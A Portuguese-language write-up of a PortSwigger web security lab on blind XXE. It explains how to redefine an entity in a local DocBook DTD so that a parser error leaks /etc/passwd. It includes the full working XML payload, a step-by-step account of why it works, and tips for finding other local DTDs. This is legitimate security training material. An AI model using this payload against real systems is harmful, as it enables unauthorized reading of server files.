# Lab 09 — Exploiting XXE to retrieve data by repurposing a local DTD

**Nível:** Expert
**URL:** https://portswigger.net/web-security/xxe/blind/lab-xxe-trigger-error-message-by-repurposing-local-dtd
**Categoria:** XXE

## Objetivo
Explorar XXE quando a aplicação bloqueia DTDs externos, reutilizando um DTD já presente no servidor para exfiltrar `/etc/passwd` via mensagem de erro do parser.

## Vulnerabilidade
Filtros bloqueiam o carregamento de DTDs externos via `SYSTEM "http://..."` e `SYSTEM "file://..."`. Porém, é possível carregar um DTD local do próprio servidor (que não é bloqueado) e redefinir uma entidade de parâmetro que ele declara — injetando código malicioso dentro de uma entidade já existente no sistema.

## Passos para resolver
1. Confirmar que DTDs externos estão bloqueados (Labs 5 e 6 retornam erro).
2. Identificar um DTD local útil no servidor — em sistemas Linux com GNOME/Yelp instalado, `/usr/share/yelp/dtd/docbookx.dtd` declara `%ISOamso;`.
3. Enviar o payload abaixo que carrega o DTD local e redefine `%ISOamso;`.
4. A cadeia de entidades redefinidas executa e o erro do parser expõe o conteúdo de `/etc/passwd`.

## Payload
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
    <!ENTITY % local_dtd SYSTEM "file:///usr/share/yelp/dtd/docbookx.dtd">
    <!ENTITY % ISOamso '
        <!ENTITY &#x25; file SYSTEM "file:///etc/passwd">
        <!ENTITY &#x25; eval "<!ENTITY &#x26;#x25; error SYSTEM &#x27;file:///nonexistent/&#x25;file;&#x27;>">
        &#x25;eval;
        &#x25;error;
    '>
    %local_dtd;
]>
<stockCheck>
    <productId>1</productId>
    <storeId>1</storeId>
</stockCheck>
```

## Por que funciona
O fluxo de execução é:
1. `%local_dtd` carrega o DTD local `/usr/share/yelp/dtd/docbookx.dtd` — isso não é bloqueado porque é um arquivo local do servidor.
2. A redefinição de `%ISOamso` sobreescreve a entidade que o DTD original declara.
3. Quando o DTD local é processado, ele chama `%ISOamso;` — que agora contém a cadeia maliciosa.
4. `%file` lê `/etc/passwd`; `%eval` define `%error` como entidade que tenta abrir `file:///nonexistent/<conteudo_passwd>`.
5. O parser falha ao abrir o caminho inexistente e lança um erro contendo o conteúdo do arquivo.

Os escapes `&#x25;` (para `%`), `&#x26;` (para `&`) e `&#x27;` (para `'`) são necessários para evitar conflitos de parsing dentro de declarações de entidades aninhadas.

**Como encontrar DTDs locais úteis:** Testar caminhos como `/usr/share/xml/`, `/usr/share/sgml/`, `/etc/xml/catalog`, ou deduzir pelo software instalado (GNOME, Java, etc.).
